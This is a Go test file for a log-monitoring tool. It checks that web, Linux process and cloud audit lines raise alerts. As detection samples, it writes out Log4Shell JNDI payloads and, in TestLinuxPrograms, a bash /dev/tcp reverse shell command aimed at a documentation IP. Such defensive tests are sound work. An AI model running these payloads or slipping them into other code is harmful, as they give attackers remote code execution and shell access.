package main

import (
	"fmt"
	"os"
	"strings"
	"testing"
	"time"

	"elucetic-watch/logfile"
	"elucetic-watch/sigma"
)

func lineOf(s, prog string) AgentLine {
	l := logfile.Parse(s, "")
	return AgentLine{T: l.T, Prog: prog, UID: "file", Msg: s, Kind: l.Kind, F: l.F}
}

func give(h *Hub, dev string, ls ...AgentLine) {
	now := time.Now()
	var es []Event
	for _, l := range ls {
		es = append(es, parseAgent(l, now))
	}
	h.Ingest(dev, es)
}

func titles(h *Hub) string {
	var s []string
	for _, a := range h.alerts {
		s = append(s, fmt.Sprint(a.Sev, " ", a.Title))
	}
	return strings.Join(s, "\n")
}

func req(path string, status int) string {
	return fmt.Sprintf(`203.0.113.9 - - [%s] "GET %s HTTP/1.1" %d 12 "-" "x"`, time.Now().Format("02/Jan/2006:15:04:05 -0700"), path, status)
}

func TestWebServerAttacks(t *testing.T) {
	h := testHub(t)
	give(h, localID, lineOf(req("/index.html", 200), "access.log"), lineOf(req("/about?x=1", 200), "access.log"))
	if len(h.alerts) != 0 || h.devs[localID].Count != 0 {
		t.Fatal(titles(h), h.devs[localID].Count)
	}
	give(h, localID, lineOf(req("/?q=%24%7Bjndi%3Aldap%3A%2F%2Fevil%2Fa%7D", 200), "access.log")) // Log4Shell, written so that only decoding shows it
	if len(h.alerts) == 0 {
		t.Fatal("Log4Shell wasn't seen")
	}
	if a := h.alerts[0]; a.Key != "203.0.113.9" || a.Events[0].IP != "203.0.113.9" {
		t.Errorf("%+v", a)
	}
	h = testHub(t)
	for i := range 40 {
		give(h, localID, lineOf(req(fmt.Sprintf("/try%d.php", i), 404), "access.log"))
	}
	if !strings.Contains(titles(h), "Many failed requests") {
		t.Error("the scan wasn't seen: ", titles(h))
	}
}

func TestLinuxPrograms(t *testing.T) {
	h := testHub(t)
	h.devs["l"] = &Device{ID: "l", Name: "srv", Kind: "agent"}
	p := func(line, image, who string) AgentLine {
		return AgentLine{T: time.Now(), Prog: "programs", UID: "0", Msg: line, Kind: "linux-program", F: map[string]string{"Image": image, "CommandLine": line, "User": "root", "LogonId": who, "ParentImage": "/bash", "a0": strings.Fields(line)[0]}}
	}
	give(h, "l", p("ls -la", "/usr/bin/ls", "4294967295"))
	if h.devs["l"].Count != 0 || len(h.alerts) != 0 {
		t.Error("a service's ls was kept")
	}
	give(h, "l", p("ls -la", "/usr/bin/ls", "1000"))
	if h.devs["l"].Count != 1 || len(h.alerts) != 0 {
		t.Error("a person's command wasn't kept", titles(h))
	}
	give(h, "l", p("bash -i >& /dev/tcp/203.0.113.9/443 0>&1", "/usr/bin/bash", "1000"))
	if len(h.alerts) != 1 || h.alerts[0].Sev < sevHigh {
		t.Error("reverse shell:", titles(h))
	}
	if h.devs["l"].Logs[sigma.LinuxPrograms].IsZero() {
		t.Error("not marked as seen")
	}
}

func TestCloud(t *testing.T) {
	h := testHub(t)
	_ = h.SwitchSigma("medium", true)
	at := time.Now().UTC().Format(time.RFC3339)
	give(h, localID,
		lineOf(`{"eventSource":"s3.amazonaws.com","eventName":"ListBuckets","awsRegion":"eu","eventTime":"`+at+`","userIdentity":{"arn":"arn:aws:iam::1:user/ann","type":"IAMUser"},"sourceIPAddress":"198.51.100.7"}`, "t.json"),
		lineOf(`{"eventSource":"cloudtrail.amazonaws.com","eventName":"StopLogging","awsRegion":"eu","eventTime":"`+at+`","userIdentity":{"arn":"arn:aws:iam::1:user/ann","type":"IAMUser"},"sourceIPAddress":"198.51.100.7"}`, "t.json"),
		lineOf(`{"Operation":"Disable Strong Authentication.","Workload":"AzureActiveDirectory","CreationTime":"2026-12-30T10:00:00","UserId":"bob@x.com"}`, "m.json"),
		lineOf(`{"riskEventType":"leakedCredentials","userPrincipalName":"eve@x.com"}`, "r.json"),
		lineOf(`{"category":"Administrative","operationName":"MICROSOFT.KUBERNETES/CONNECTEDCLUSTERS/PODS/DELETE","caller":"zed@x.com"}`, "a.json"))
	s := titles(h)
	for _, w := range []string{"CloudTrail", "bob@x.com", "eve@x.com", "zed@x.com"} {
		if !strings.Contains(s, w) {
			t.Errorf("nothing about %s in\n%s", w, s)
		}
	}
	if h.devs[localID].Count != 5 {
		t.Error("cloud lines are kept", h.devs[localID].Count)
	}
}

func TestLogFilesOnThisPC(t *testing.T) {
	h := testHub(t)
	p := t.TempDir() + "/access.log"
	_ = os.WriteFile(p, []byte(req("/${jndi:ldap://old/a}", 200)+"\n"), 0o600)
	if h.SetLogFiles("access.log") == nil {
		t.Error("not a whole path")
	}
	if err := h.SetLogFiles(p); err != nil {
		t.Fatal(err)
	}
	pl, ls, _ := fileLines(h.set.LogFiles, nil)
	if len(ls) != 0 {
		t.Error("the past isn't news")
	}
	f, _ := os.OpenFile(p, os.O_APPEND|os.O_WRONLY, 0o600)
	_, _ = f.WriteString(req("/${jndi:ldap://new/a}", 200) + "\n")
	_ = f.Close()
	if _, ls, _ = fileLines(h.set.LogFiles, pl); len(ls) != 1 {
		t.Fatal(ls)
	}
	give(h, localID, ls...)
	if len(h.alerts) == 0 {
		t.Error("nothing")
	}
}
